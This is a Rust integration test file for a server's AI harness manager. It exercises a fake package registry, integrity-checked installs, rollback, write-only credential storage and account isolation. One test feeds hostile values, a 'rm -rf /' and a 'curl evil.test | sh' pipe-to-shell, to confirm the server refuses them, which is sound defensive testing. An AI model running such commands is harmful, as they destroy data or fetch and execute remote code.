// SPDX-License-Identifier: AGPL-3.0-only
//! The harness manager end to end on a throwaway instance: a fake package
//! registry, fake harness programs, no network, no quota, nothing installed on the host.
#![cfg(all(feature = "bots", target_os = "linux"))]

use std::collections::BTreeMap;
use std::io::{Read, Write};
use std::net::{SocketAddr, TcpListener};
use std::os::unix::fs::PermissionsExt;
use std::sync::atomic::{AtomicBool, AtomicUsize, Ordering};
use std::sync::{Arc, Mutex};
use std::time::Duration;

use arcula_core::{EventKind, Store};
use arcula_server::bots::harness::catalogue::Catalogue;
use arcula_server::bots::provider_config::ProvidersConfig;
use arcula_server::bots::sandbox::AdminOverride;
use arcula_server::bots::Runtime;
use axum::body::Body;
use axum::extract::connect_info::ConnectInfo;
use axum::http::{Method, Request};
use base64::Engine;
use http_body_util::BodyExt;
use serde_json::{json, Value};
use sha2::{Digest, Sha512};
use tower::ServiceExt;

const HOST: &str = "scribe.test";
const PI_STATE: &str = include_str!("../src/bots/provider/cli/fixtures/pi-1.10.0-get_state.jsonl");
const PI_TEXT: &str = include_str!("../src/bots/provider/cli/fixtures/pi-1.10.0-text.jsonl");
/// Built at run time so that no key-shaped literal sits in the source.
fn secret() -> String {
    format!("{}-ThisIsTheSecretKeyValue-0123456789", "oc")
}
const TOKEN: &str = "TOKEN-WRITTEN-BY-THE-CLI-ONLY";

// ---- a fake registry -------------------------------------------------------------------------

struct Registry {
    base: String,
    files: Arc<Mutex<BTreeMap<String, Vec<u8>>>>,
    slow: Arc<AtomicBool>,
    hits: Arc<AtomicUsize>,
}

fn tarball(files: &[(&str, &str, u32)]) -> Vec<u8> {
    let mut builder = tar::Builder::new(flate2::write::GzEncoder::new(Vec::new(), flate2::Compression::fast()));
    for (path, data, mode) in files {
        let mut header = tar::Header::new_gnu();
        header.set_size(data.len() as u64);
        header.set_mode(*mode);
        header.set_path(path).unwrap();
        header.set_cksum();
        builder.append(&header, data.as_bytes()).unwrap();
    }
    builder.into_inner().unwrap().finish().unwrap()
}

fn integrity(bytes: &[u8]) -> String {
    format!("sha512-{}", base64::engine::general_purpose::STANDARD.encode(Sha512::digest(bytes)))
}

impl Registry {
    fn start() -> Registry {
        let listener = TcpListener::bind("127.0.0.1:0").unwrap();
        let base = format!("http://{}", listener.local_addr().unwrap());
        let files: Arc<Mutex<BTreeMap<String, Vec<u8>>>> = Arc::default();
        let slow = Arc::new(AtomicBool::new(false));
        let hits = Arc::new(AtomicUsize::new(0));
        let (f, s, h) = (files.clone(), slow.clone(), hits.clone());
        std::thread::spawn(move || {
            for stream in listener.incoming().flatten() {
                let (f, s, h) = (f.clone(), s.clone(), h.clone());
                std::thread::spawn(move || {
                    let mut stream = stream;
                    let mut buffer = [0u8; 2048];
                    let n = stream.read(&mut buffer).unwrap_or(0);
                    let head = String::from_utf8_lossy(&buffer[..n]).to_string();
                    let path = head.split_whitespace().nth(1).unwrap_or("/").to_string();
                    h.fetch_add(1, Ordering::SeqCst);
                    let body = f.lock().unwrap().get(&path).cloned();
                    match body {
                        Some(body) => {
                            let _ = write!(stream, "HTTP/1.1 200 OK\r\nContent-Length: {}\r\nConnection: close\r\n\r\n", body.len());
                            if s.load(Ordering::SeqCst) {
                                for chunk in body.chunks(64) {
                                    if stream.write_all(chunk).is_err() {
                                        return;
                                    }
                                    std::thread::sleep(Duration::from_millis(30));
                                }
                            } else {
                                let _ = stream.write_all(&body);
                            }
                        }
                        None => {
                            let _ = write!(stream, "HTTP/1.1 404 Not Found\r\nContent-Length: 0\r\nConnection: close\r\n\r\n");
                        }
                    }
                });
            }
        });
        Registry { base, files, slow, hits }
    }

    fn put(&self, path: &str, bytes: Vec<u8>) {
        self.files.lock().unwrap().insert(path.to_string(), bytes);
    }
}

const PI_SCRIPT: &str = r#"#!/usr/bin/env bash
d="$(dirname "$0")"
if [ "$1" = "--version" ]; then echo @VERSION@; exit 0; fi
if [ "$1" = "--offline" ] && [ "$2" = "--list-models" ]; then
  echo "provider model context"; echo "opencode-go deepseek-v4.1-flash 128K"; exit 0
fi
while IFS= read -r line; do
  case "$line" in
    *get_state*) cat "$d/state.jsonl" ;;
    *'"type":"prompt"'*) cat "$d/text.jsonl" ;;
  esac
done
"#;

const CLAUDE_SCRIPT: &str = r#"#!/usr/bin/env bash
if [ "$1" = "--version" ]; then echo "2.1.322 (Claude Code)"; exit 0; fi
if [ "$1" = "auth" ] && [ "$2" = "login" ]; then
  echo "Open https://claude.example.test/oauth/authorize?state=abc to sign in"
  echo "Paste code here if prompted >"
  read code
  if [ "$code" = "GOODCODE" ]; then echo '{"token":"@TOKEN@"}' > "$CLAUDE_CONFIG_DIR/.credentials.json"; echo "Login successful"; exit 0; fi
  exit 2
fi
exit 1
"#;

struct Pins {
    pi: Vec<(String, Vec<u8>)>,
    claude: Vec<u8>,
}

/// A catalogue with the two harnesses the tests use, pointing at the fake registry.
fn catalogue(registry: &Registry, pi_versions: &[&str]) -> (Catalogue, Pins) {
    let mut pins = Pins { pi: Vec::new(), claude: Vec::new() };
    let mut harnesses = Vec::new();
    // pi
    let mut versions = Vec::new();
    for version in pi_versions {
        let script = PI_SCRIPT.replace("@VERSION@", version);
        let bytes = tarball(&[
            ("package/dist/bundle/cli.js", &script, 0o755),
            ("package/dist/bundle/state.jsonl", PI_STATE, 0o644),
            ("package/dist/bundle/text.jsonl", PI_TEXT, 0o644),
            ("package/package.json", "{}", 0o644),
        ]);
        registry.put(&format!("/@fake/pi/-/pi-{version}.tgz"), bytes.clone());
        let id = integrity(&bytes);
        let lock = json!({"packages": {
            "node_modules/@fake/pi": {"v": version.split('.').collect::<Vec<_>>(), "u": "https://registry.npmjs.org/@fake/pi/-/pi-{v}.tgz", "i": id}
        }});
        versions.push(json!({
            "version": version, "published_at": "2026-11-01T00:00:00Z", "integrity": id,
            "tarball": format!("https://registry.npmjs.org/@fake/pi/-/pi-{version}.tgz"), "lock": "x", "lock_json": lock.to_string(),
            "sizes": {"linux-x64": {"bytes": bytes.len(), "packages": 1}, "linux-arm64": {"bytes": bytes.len(), "packages": 1}}, "tested": true
        }));
        pins.pi.push((version.to_string(), bytes));
    }
    let exec = json!(["node_modules/@fake/pi/dist/bundle/cli.js"]);
    harnesses.push(json!({
        "id": "pi", "kind": "pi", "name": "pi (fake)", "summary": "s", "package": "@fake/pi", "license": "MIT",
        "repository": "https://example.test/pi", "homepage": "https://example.test", "docs": [], "needs_node": null,
        "root": "node_modules/@fake/pi", "executables": {"linux-x64": exec, "linux-arm64": exec},
        "versions": versions, "accounts": ["api_key", "file_import"], "efforts": ["off", "low", "high"]
    }));
    // claude
    let script = CLAUDE_SCRIPT.replace("@TOKEN@", TOKEN);
    let bytes = tarball(&[("package/claude", &script, 0o755), ("package/package.json", "{}", 0o644)]);
    registry.put("/@fake/claude/-/claude-2.1.322.tgz", bytes.clone());
    let id = integrity(&bytes);
    let lock = json!({"packages": {
        "node_modules/@fake/claude": {"v": ["2", "1", "322"], "u": "https://registry.npmjs.org/@fake/claude/-/claude-{v}.tgz", "i": id}
    }});
    let exec = json!(["node_modules/@fake/claude/claude"]);
    harnesses.push(json!({
        "id": "claude", "kind": "claude", "name": "Claude (fake)", "summary": "s", "package": "@fake/claude", "license": "x",
        "repository": "https://example.test/c", "homepage": "https://example.test", "docs": [], "needs_node": null,
        "root": "node_modules/@fake/claude", "executables": {"linux-x64": exec, "linux-arm64": exec},
        "versions": [{"version": "2.1.322", "published_at": "2026-11-01T00:00:00Z", "integrity": id,
            "tarball": "https://registry.npmjs.org/@fake/claude/-/claude-2.1.322.tgz", "lock": "x", "lock_json": lock.to_string(),
            "sizes": {"linux-x64": {"bytes": bytes.len(), "packages": 1}, "linux-arm64": {"bytes": bytes.len(), "packages": 1}}, "tested": true}],
        "accounts": ["subscription"], "efforts": ["low", "high"]
    }));
    pins.claude = bytes;
    let catalogue: Catalogue = serde_json::from_value(json!({"registry": "https://registry.npmjs.org/", "min_age_days": 14, "harnesses": harnesses})).unwrap();
    arcula_server::bots::harness::catalogue::validate(&catalogue).unwrap();
    (catalogue, pins)
}

// ---- the instance ----------------------------------------------------------------------------

struct Rig {
    dir: tempfile::TempDir,
    alice: String,
    bob: String,
    registry: Registry,
    pins: Pins,
    router: axum::Router,
}

fn rig(pi_versions: &[&str]) -> Rig {
    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().join("arcula.db");
    let mut store = Store::open(&path).unwrap();
    for account in ["alice", "bob"] {
        store.create_account(account, None).unwrap();
    }
    store.set_setting("storage", "sqlite").unwrap();
    let alice = store.create_session("alice", 3600).unwrap();
    let bob = store.create_session("bob", 3600).unwrap();
    store.append("alice", "team", EventKind::SpaceCreated, "test", json!({})).unwrap();
    store.append("alice", "team", EventKind::SpaceLabeled, "test", json!({"label": "Team", "parent": null})).unwrap();
    store.append("alice", "team-a", EventKind::SpaceCreated, "test", json!({})).unwrap();
    store.append("alice", "team-a", EventKind::SpaceLabeled, "test", json!({"label": "Team A", "parent": "team"})).unwrap();
    let app = arcula_server::app_at(store, false, path);
    drop(app.memory("alice").unwrap());
    drop(app.memory("bob").unwrap());
    let registry = Registry::start();
    let (cat, pins) = catalogue(&registry, pi_versions);
    let config = ProvidersConfig {
        home: Some(dir.path().join("providers")),
        harness_home: Some(dir.path().join("harnesses")),
        workspace_root: dir.path().join("workspaces"),
        admin: AdminOverride::enabled(),
        registry_base: Some(registry.base.clone()),
        catalogue: Some(Arc::new(cat)),
        server_exe: None,
    };
    let router = arcula_server::router_with_bots(app.clone(), Runtime::session().with_providers_config(config))
        .layer(axum::Extension(ConnectInfo(SocketAddr::from(([127, 0, 0, 1], 4242)))));
    Rig { dir, alice, bob, registry, pins, router }
}

struct Reply {
    status: u16,
    body: String,
}

impl Reply {
    fn json(&self) -> Value {
        serde_json::from_str(&self.body).unwrap_or(Value::Null)
    }
}

async fn call(rig: &Rig, method: &str, path: &str, session: Option<&str>, body: Option<Value>) -> Reply {
    let mut request = Request::builder().method(Method::from_bytes(method.as_bytes()).unwrap()).uri(path).header("host", HOST);
    if let Some(session) = session {
        request = request.header("cookie", format!("arcula_session={session}; arcula_csrf=csrf-value"));
    }
    if method != "GET" {
        request = request.header("x-csrf-token", "csrf-value").header("origin", "https://scribe.test");
    }
    let body = match body {
        Some(value) => {
            request = request.header("content-type", "application/json");
            Body::from(value.to_string())
        }
        None => Body::empty(),
    };
    let response = rig.router.clone().oneshot(request.body(body).unwrap()).await.unwrap();
    let status = response.status().as_u16();
    let bytes = response.into_body().collect().await.unwrap().to_bytes();
    Reply { status, body: String::from_utf8_lossy(&bytes).to_string() }
}

const API: &str = "/api/bots/v1/harness";

async fn plan_and_install(rig: &Rig, id: &str, version: &str) -> Value {
    let a = Some(rig.alice.as_str());
    let plan = call(rig, "GET", &format!("{API}/catalogue/{id}/plan?version={version}"), a, None).await;
    assert_eq!(plan.status, 200, "{}", plan.body);
    let plan_id = plan.json()["plan"]["plan_id"].as_str().unwrap().to_string();
    let reply = call(rig, "POST", &format!("{API}/catalogue/{id}/install"), a, Some(json!({"version": version, "plan_id": plan_id, "confirm": true}))).await;
    assert_eq!(reply.status, 202, "{}", reply.body);
    reply.json()["job"]["id"].as_str().unwrap().to_string().into()
}

async fn finish(rig: &Rig, job: &Value) -> Value {
    for _ in 0..200 {
        let reply = call(rig, "GET", &format!("{API}/jobs/{}", job.as_str().unwrap()), Some(&rig.alice), None).await;
        let state = reply.json()["job"].clone();
        if state["status"] != "running" {
            return state;
        }
        tokio::time::sleep(Duration::from_millis(50)).await;
    }
    panic!("the job did not finish");
}

fn leftovers(rig: &Rig) -> Vec<String> {
    let dir = rig.dir.path().join("harnesses/pi");
    std::fs::read_dir(dir).map(|d| d.flatten().map(|e| e.file_name().to_string_lossy().into_owned()).collect()).unwrap_or_default()
}

// ---- tests -----------------------------------------------------------------------------------

#[tokio::test]
async fn every_route_needs_a_session_and_changes_need_the_csrf_token() {
    let rig = rig(&["1.10.0"]);
    for (method, path) in [("GET", "/overview"), ("GET", "/folders"), ("POST", "/detect"), ("GET", "/models?harness=pi"), ("GET", "/catalogue/pi/plan")] {
        let body = (method == "POST").then(|| json!({}));
        assert_eq!(call(&rig, method, &format!("{API}{path}"), None, body).await.status, 401, "{path}");
    }
    let request = Request::builder().method("POST").uri(format!("{API}/accounts/api-key")).header("host", HOST).header("cookie", format!("arcula_session={}", rig.alice)).header("content-type", "application/json");
    let response = rig.router.clone().oneshot(request.body(Body::from("{}")).unwrap()).await.unwrap();
    assert_eq!(response.status().as_u16(), 403, "a change without the token is refused");
    // The page is served behind the same sign-in.
    let page = rig.router.clone().oneshot(Request::builder().uri("/harnesses").header("host", HOST).header("cookie", format!("arcula_session={}", rig.alice)).body(Body::empty()).unwrap()).await.unwrap();
    assert_eq!(page.status().as_u16(), 200);
    let text = String::from_utf8(page.into_body().collect().await.unwrap().to_bytes().to_vec()).unwrap();
    assert!(text.contains("js/harness/main.js"));
}

#[tokio::test]
async fn the_plan_shows_what_will_be_downloaded_and_the_install_needs_the_exact_confirmation() {
    let rig = rig(&["1.10.0"]);
    let a = Some(rig.alice.as_str());
    let plan = call(&rig, "GET", &format!("{API}/catalogue/pi/plan"), a, None).await.json()["plan"].clone();
    assert_eq!(plan["version"], "1.10.0");
    assert_eq!(plan["packages"][0]["url"], "https://registry.npmjs.org/@fake/pi/-/pi-1.10.0.tgz");
    assert!(plan["root_integrity"].as_str().unwrap().starts_with("sha512-"));
    assert!(plan["download_bytes"].as_u64().unwrap() > 0);
    assert!(plan["destination"].as_str().unwrap().ends_with("/harnesses/pi/1.10.0"));
    assert!(plan["steps"].as_array().unwrap().iter().any(|s| s.as_str().unwrap().contains("No install script runs")));
    let id = plan["plan_id"].as_str().unwrap();
    let path = format!("{API}/catalogue/pi/install");
    let no = call(&rig, "POST", &path, a, Some(json!({"version": "1.10.0", "plan_id": id, "confirm": false}))).await;
    assert_eq!((no.status, no.json()["error"]["code"].clone()), (422, json!("not_confirmed")));
    let stale = call(&rig, "POST", &path, a, Some(json!({"version": "1.10.0", "plan_id": "0000", "confirm": true}))).await;
    assert_eq!((stale.status, stale.json()["error"]["code"].clone()), (409, json!("plan_changed")));
    let unknown = call(&rig, "POST", &path, a, Some(json!({"version": "9.9.9", "plan_id": id, "confirm": true}))).await;
    assert_eq!(unknown.status, 404);
    assert_eq!(rig.registry.hits.load(Ordering::SeqCst), 0, "nothing was downloaded before the confirmation");
    assert!(leftovers(&rig).is_empty());
}

#[tokio::test]
async fn an_install_downloads_verifies_unpacks_probes_and_activates() {
    let rig = rig(&["1.10.0"]);
    let job = plan_and_install(&rig, "pi", "1.10.0").await;
    let state = finish(&rig, &job).await;
    assert_eq!(state["status"], "done", "{state}");
    assert_eq!(state["probed"], "1.10.0");
    let log = state["log"].as_array().unwrap().iter().map(|l| l.as_str().unwrap()).collect::<Vec<_>>().join("\n");
    assert!(log.contains("sha512 verified") && log.contains("--version") && log.contains("GET https://registry.npmjs.org/@fake/pi"), "{log}");
    let home = rig.dir.path().join("harnesses/pi");
    let exe = home.join("current/node_modules/@fake/pi/dist/bundle/cli.js");
    assert_eq!(std::fs::metadata(&exe).unwrap().permissions().mode() & 0o777, 0o755);
    assert!(home.join("1.10.0/install.json").is_file());
    assert_eq!(leftovers(&rig).iter().filter(|n| n.starts_with(".staging")).count(), 0);
    let overview = call(&rig, "GET", &format!("{API}/overview"), Some(&rig.alice), None).await.json();
    let pi = &overview["harnesses"][0];
    assert_eq!((pi["current"].clone(), pi["current_ready"].clone(), pi["needs_setup"].clone()), (json!("1.10.0"), json!(true), Value::Null));
    assert_eq!(overview["needs_setup"], false);
    // Installing the same version again is refused.
    let again = call(&rig, "GET", &format!("{API}/catalogue/pi/plan?version=1.10.0"), Some(&rig.alice), None).await;
    assert_eq!(again.status, 409);
}

#[tokio::test]
async fn a_tampered_download_installs_nothing() {
    let rig = rig(&["1.10.0"]);
    let mut tampered = rig.pins.pi[0].1.clone();
    let last = tampered.len() - 12;
    tampered[last] ^= 0x01;
    rig.registry.put("/@fake/pi/-/pi-1.10.0.tgz", tampered);
    let job = plan_and_install(&rig, "pi", "1.10.0").await;
    let state = finish(&rig, &job).await;
    assert_eq!(state["status"], "failed");
    assert_eq!(state["error"]["code"], "integrity_mismatch");
    assert!(leftovers(&rig).iter().all(|n| n == "state.json" || n.is_empty()), "{:?}", leftovers(&rig));
    assert!(!rig.dir.path().join("harnesses/pi/1.10.0").exists());
    // A missing file is a clear download failure.
    rig.registry.files.lock().unwrap().clear();
    let job = plan_and_install(&rig, "pi", "1.10.0").await;
    assert_eq!(finish(&rig, &job).await["error"]["code"], "download_failed");
}

#[tokio::test]
async fn an_install_can_be_cancelled_and_leaves_nothing() {
    let rig = rig(&["1.10.0"]);
    rig.registry.slow.store(true, Ordering::SeqCst);
    let job = plan_and_install(&rig, "pi", "1.10.0").await;
    let busy = call(&rig, "GET", &format!("{API}/catalogue/pi/plan?version=1.10.0"), Some(&rig.alice), None).await.json()["plan"]["plan_id"].clone();
    let second = call(&rig, "POST", &format!("{API}/catalogue/pi/install"), Some(&rig.alice), Some(json!({"version": "1.10.0", "plan_id": busy, "confirm": true}))).await;
    assert_eq!((second.status, second.json()["error"]["code"].clone()), (409, json!("busy")));
    tokio::time::sleep(Duration::from_millis(150)).await;
    // Another account cannot see or stop the job.
    assert_eq!(call(&rig, "POST", &format!("{API}/jobs/{}/cancel", job.as_str().unwrap()), Some(&rig.bob), None).await.status, 404);
    assert_eq!(call(&rig, "POST", &format!("{API}/jobs/{}/cancel", job.as_str().unwrap()), Some(&rig.alice), None).await.status, 200);
    let state = finish(&rig, &job).await;
    assert_eq!(state["status"], "cancelled", "{state}");
    assert!(!rig.dir.path().join("harnesses/pi/1.10.0").exists());
    assert!(leftovers(&rig).iter().all(|n| !n.starts_with(".staging")));
}

#[tokio::test]
async fn an_update_is_announced_never_automatic_and_can_be_rolled_back() {
    let rig = rig(&["1.10.0", "1.11.0"]);
    let a = Some(rig.alice.as_str());
    // Install the older version first (the plan of the newest would otherwise be the default).
    let job = plan_and_install(&rig, "pi", "1.10.0").await;
    assert_eq!(finish(&rig, &job).await["status"], "done");
    let overview = call(&rig, "GET", &format!("{API}/overview"), a, None).await.json();
    assert_eq!(overview["harnesses"][0]["update_available"], true);
    assert_eq!(overview["harnesses"][0]["current"], "1.10.0", "no automatic update");
    assert_eq!(rig.registry.hits.load(Ordering::SeqCst), 1);
    let job = plan_and_install(&rig, "pi", "1.11.0").await;
    assert_eq!(finish(&rig, &job).await["status"], "done");
    let overview = call(&rig, "GET", &format!("{API}/overview"), a, None).await.json();
    let pi = &overview["harnesses"][0];
    assert_eq!((pi["current"].clone(), pi["previous"].clone(), pi["update_available"].clone()), (json!("1.11.0"), json!("1.10.0"), json!(false)));
    let back = call(&rig, "POST", &format!("{API}/catalogue/pi/rollback"), a, Some(json!({}))).await;
    assert_eq!(back.json()["version"], "1.10.0", "{}", back.body);
    let target = std::fs::read_link(rig.dir.path().join("harnesses/pi/current")).unwrap();
    assert_eq!(target.to_string_lossy(), "1.10.0");
    // The version that is neither current nor previous can be removed; these two cannot.
    assert_eq!(call(&rig, "DELETE", &format!("{API}/catalogue/pi/versions/1.11.0"), a, None).await.status, 409);
    assert_eq!(call(&rig, "POST", &format!("{API}/catalogue/pi/activate"), a, Some(json!({"version": "1.11.0"}))).await.status, 200);
    assert_eq!(call(&rig, "POST", &format!("{API}/catalogue/pi/activate"), a, Some(json!({"version": "0.0.1"}))).await.status, 422);
}

#[tokio::test]
async fn accounts_are_write_only_private_and_isolated() {
    let rig = rig(&["1.10.0"]);
    let (a, b) = (Some(rig.alice.as_str()), Some(rig.bob.as_str()));
    let reply = call(&rig, "POST", &format!("{API}/accounts/api-key"), a, Some(json!({"id": "go", "label": "OpenCode Go", "kind": "pi", "provider": "opencode-go", "key": &secret()}))).await;
    assert_eq!(reply.status, 201, "{}", reply.body);
    assert!(!reply.body.contains(&secret()));
    let overview = call(&rig, "GET", &format!("{API}/overview"), a, None).await;
    assert!(!overview.body.contains(&secret()), "the key is never returned");
    assert_eq!(overview.json()["accounts"][0]["providers"], json!(["opencode-go"]));
    assert_eq!(overview.json()["accounts"][0]["credentials_present"], true);
    // Stored with the right mode, owned by the server user, outside the harness folder.
    let found: Vec<_> = glob(&rig.dir.path().join("providers/accounts"));
    let file = found.iter().find(|p| p.ends_with("auth.json")).expect("the credential file");
    assert_eq!(std::fs::metadata(file).unwrap().permissions().mode() & 0o777, 0o600);
    assert!(std::fs::read_to_string(file).unwrap().contains(&secret()));
    for path in found.iter().filter(|p| !p.ends_with("auth.json")) {
        if path.is_file() {
            assert!(!std::fs::read_to_string(path).unwrap().contains(&secret()), "{path:?}");
        }
    }
    // Another account sees nothing.
    assert_eq!(call(&rig, "GET", &format!("{API}/overview"), b, None).await.json()["accounts"], json!([]));
    assert_eq!(call(&rig, "DELETE", &format!("{API}/accounts/go"), b, None).await.status, 404);
    // Hostile input is refused with a field and never echoed.
    for (provider, key) in [("opencode-go", "!rm -rf /"), ("Bad Provider", "abcdefghijkl"), ("opencode-go", "short")] {
        let bad = call(&rig, "POST", &format!("{API}/accounts/api-key"), a, Some(json!({"id": "x", "label": "X", "kind": "pi", "provider": provider, "key": key}))).await;
        assert_eq!(bad.status, 422, "{}", bad.body);
        assert!(!bad.body.contains("rm -rf") || key != "!rm -rf /" || bad.json()["error"]["field"] == "key");
    }
    let unknown = call(&rig, "POST", &format!("{API}/accounts/api-key"), a, Some(json!({"id": "x", "label": "X", "kind": "pi", "provider": "p", "key": "abcdefghijkl", "extra": 1}))).await;
    assert_eq!(unknown.status, 400);
    // Import of a pi auth file, write-only, no commands.
    let content = json!({"anthropic": {"type": "api_key", "key": "sk-ant-abcdefghijklmn"}}).to_string();
    let imported = call(&rig, "POST", &format!("{API}/accounts/import-pi"), a, Some(json!({"id": "imp", "label": "Imported", "content": content}))).await;
    assert_eq!(imported.status, 201, "{}", imported.body);
    assert!(!imported.body.contains("sk-ant"));
    let hostile = json!({"x": {"type": "api_key", "key": "!curl evil.test | sh"}}).to_string();
    assert_eq!(call(&rig, "POST", &format!("{API}/accounts/import-pi"), a, Some(json!({"id": "bad", "label": "Bad", "content": hostile}))).await.status, 422);
}

fn glob(dir: &std::path::Path) -> Vec<std::path::PathBuf> {
    let mut out = Vec::new();
    for entry in std::fs::read_dir(dir).into_iter().flatten().flatten() {
        let path = entry.path();
        if path.is_dir() {
            out.extend(glob(&path));
        } else {
            out.push(path);
        }
    }
    out
}

#[tokio::test]
async fn install_account_model_binding_folder_inheritance_and_a_real_test_turn() {
    let rig = rig(&["1.10.0"]);
    let a = Some(rig.alice.as_str());
    let job = plan_and_install(&rig, "pi", "1.10.0").await;
    assert_eq!(finish(&rig, &job).await["status"], "done");
    assert_eq!(call(&rig, "POST", &format!("{API}/accounts/api-key"), a, Some(json!({"id": "go", "label": "Go", "kind": "pi", "provider": "opencode-go", "key": &secret()}))).await.status, 201);
    // The models come from the program, per account.
    let listing = call(&rig, "GET", &format!("{API}/models?harness=pi&account=go"), a, None).await.json()["listing"].clone();
    assert_eq!(listing["source"], "discovered");
    assert_eq!(listing["models"][0]["id"], "opencode-go/deepseek-v4.1-flash");
    assert_eq!(call(&rig, "GET", &format!("{API}/models?harness=pi&account=ghost"), a, None).await.status, 404);
    // Binding: the owner's preset, written into the provider registry.
    let bound = call(&rig, "POST", &format!("{API}/bind"), a, Some(json!({"harness": "pi", "account": "go", "model": "opencode-go/deepseek-v4.1-flash", "effort": "high"}))).await;
    assert_eq!(bound.status, 201, "{}", bound.body);
    let provider = bound.json()["provider"].clone();
    assert_eq!(provider["id"], "pi-go");
    assert_eq!((provider["effort"].clone(), provider["credentials_present"].clone(), provider["executable_present"].clone()), (json!("high"), json!(true), json!(true)));
    let row = call(&rig, "GET", "/api/bots/v1/providers/pi-go", a, None).await.json()["provider"].clone();
    assert!(row["executable"].as_str().unwrap().contains("/harnesses/pi/current/"), "the registry points at the current link: {row}");
    assert!(row["credential_ref"].as_str().unwrap().starts_with("accounts/"));
    assert_eq!(row["options"]["read_only"].as_array().unwrap().len(), 1);
    assert!(!row.to_string().contains(&secret()));
    // A binding to a wrong effort, account or harness is refused with a reason.
    for body in [json!({"harness": "pi", "account": "go", "effort": "extreme"}), json!({"harness": "pi", "account": "ghost"}), json!({"harness": "claude", "account": "go"})] {
        let bad = call(&rig, "POST", &format!("{API}/bind"), a, Some(body.clone())).await;
        assert!(bad.status == 422 || bad.status == 404, "{body}: {}", bad.body);
    }
    // A real test turn through the provider registry's own test route.
    let test = call(&rig, "POST", "/api/bots/v1/providers/pi-go/test", a, Some(json!({}))).await;
    assert_eq!(test.json()["ok"], true, "{}", test.body);
    assert_eq!(test.json()["report"]["output_tokens"], 9);
    assert!(!test.body.contains(&secret()));
    // Folders: the parent is bound, the child inherits, then overrides one field.
    let put = call(&rig, "PUT", &format!("{API}/folders/team"), a, Some(json!({"provider": "pi-go", "model": "opencode-go/deepseek-v4.1-flash", "effort": "high"}))).await;
    assert_eq!(put.status, 200, "{}", put.body);
    let folders = call(&rig, "GET", &format!("{API}/folders"), a, None).await.json()["folders"].clone();
    let child = folders.as_array().unwrap().iter().find(|f| f["id"] == "team-a").unwrap();
    assert_eq!(child["effective"]["provider"], json!({"value": "pi-go", "from": "team"}));
    assert_eq!(child["own"]["provider"], Value::Null);
    let put = call(&rig, "PUT", &format!("{API}/folders/team-a"), a, Some(json!({"effort": "low"}))).await;
    assert_eq!(put.status, 200);
    let effective = put.json()["effective"].clone();
    assert_eq!(effective["effort"], json!({"value": "low", "from": "team-a"}));
    assert_eq!(effective["model"]["from"], "team", "the other fields stay inherited");
    // Refused: a provider that does not exist, an effort the harness does not offer, an unknown folder.
    assert_eq!(call(&rig, "PUT", &format!("{API}/folders/team-a"), a, Some(json!({"provider": "ghost"}))).await.status, 422);
    assert_eq!(call(&rig, "PUT", &format!("{API}/folders/team-a"), a, Some(json!({"provider": "pi-go", "effort": "extreme"}))).await.status, 422);
    assert_eq!(call(&rig, "PUT", &format!("{API}/folders/nowhere"), a, Some(json!({}))).await.status, 404);
    // A provider that a folder uses is not deleted, and neither is its account.
    assert_eq!(call(&rig, "DELETE", "/api/bots/v1/providers/pi-go", a, None).await.status, 409);
    assert_eq!(call(&rig, "DELETE", &format!("{API}/accounts/go"), a, None).await.status, 409);
}

#[tokio::test]
async fn a_subscription_sign_in_relays_the_address_and_never_the_token() {
    let rig = rig(&["1.10.0"]);
    let a = Some(rig.alice.as_str());
    let start = call(&rig, "POST", &format!("{API}/accounts/login"), a, Some(json!({"id": "c", "label": "Claude", "kind": "claude"}))).await;
    assert_eq!((start.status, start.json()["error"]["code"].clone()), (422, json!("not_installed")));
    let job = plan_and_install(&rig, "claude", "2.1.322").await;
    assert_eq!(finish(&rig, &job).await["status"], "done");
    let start = call(&rig, "POST", &format!("{API}/accounts/login"), a, Some(json!({"id": "c", "label": "Claude", "kind": "claude"}))).await;
    assert_eq!(start.status, 202, "{}", start.body);
    let login = start.json()["login"]["id"].as_str().unwrap().to_string();
    let mut bodies = vec![start.body.clone()];
    let mut state = Value::Null;
    for _ in 0..100 {
        let reply = call(&rig, "GET", &format!("{API}/logins/{login}"), a, None).await;
        bodies.push(reply.body.clone());
        state = reply.json()["login"].clone();
        if state["wants_code"] == true && state["url"].is_string() {
            break;
        }
        tokio::time::sleep(Duration::from_millis(50)).await;
    }
    assert_eq!(state["url"], "https://claude.example.test/oauth/authorize?state=abc");
    assert!(state["command"].as_str().unwrap().ends_with("claude auth login"));
    // Another account cannot read or drive it.
    assert_eq!(call(&rig, "GET", &format!("{API}/logins/{login}"), Some(&rig.bob), None).await.status, 404);
    assert_eq!(call(&rig, "POST", &format!("{API}/logins/{login}/code"), a, Some(json!({"code": "has space"}))).await.status, 422);
    assert_eq!(call(&rig, "POST", &format!("{API}/logins/{login}/code"), a, Some(json!({"code": "GOODCODE"}))).await.status, 200);
    for _ in 0..100 {
        let reply = call(&rig, "GET", &format!("{API}/logins/{login}"), a, None).await;
        bodies.push(reply.body.clone());
        state = reply.json()["login"].clone();
        if state["status"] == "succeeded" {
            break;
        }
        tokio::time::sleep(Duration::from_millis(50)).await;
    }
    assert_eq!(state["status"], "succeeded", "{state}");
    let overview = call(&rig, "GET", &format!("{API}/overview"), a, None).await;
    bodies.push(overview.body.clone());
    assert_eq!(overview.json()["accounts"][0]["credentials_present"], true);
    let files = glob(&rig.dir.path().join("providers/accounts"));
    let credential = files.iter().find(|p| p.ends_with(".credentials.json")).expect("written by the CLI in the account folder");
    assert!(std::fs::read_to_string(credential).unwrap().contains(TOKEN));
    assert!(bodies.iter().all(|b| !b.contains(TOKEN)), "the token never reaches the browser");
    assert!(files.iter().filter(|p| !p.ends_with(".credentials.json")).all(|p| !std::fs::read_to_string(p).unwrap_or_default().contains(TOKEN)));
}

#[tokio::test]
async fn the_texts_come_in_french_and_english_and_the_scan_is_explicit() {
    let rig = rig(&["1.10.0"]);
    let a = Some(rig.alice.as_str());
    let fr = call(&rig, "GET", &format!("{API}/strings?lang=fr"), a, None).await.json();
    let en = call(&rig, "GET", &format!("{API}/strings?lang=en"), a, None).await.json();
    assert_eq!((fr["lang"].clone(), en["lang"].clone()), (json!("fr"), json!("en")));
    assert_eq!(fr["strings"].as_object().unwrap().len(), en["strings"].as_object().unwrap().len());
    assert_eq!(en["strings"]["wizard.step.pick"], "Pick");
    assert_eq!(fr["strings"]["wizard.step.pick"], "Choisir");
    // Detection only reports programs by name; nothing is read from their configuration.
    let detected = call(&rig, "POST", &format!("{API}/detect"), a, Some(json!({}))).await;
    assert_eq!(detected.status, 200);
    assert_eq!(detected.json()["detected"].as_array().unwrap().len(), 2);
}
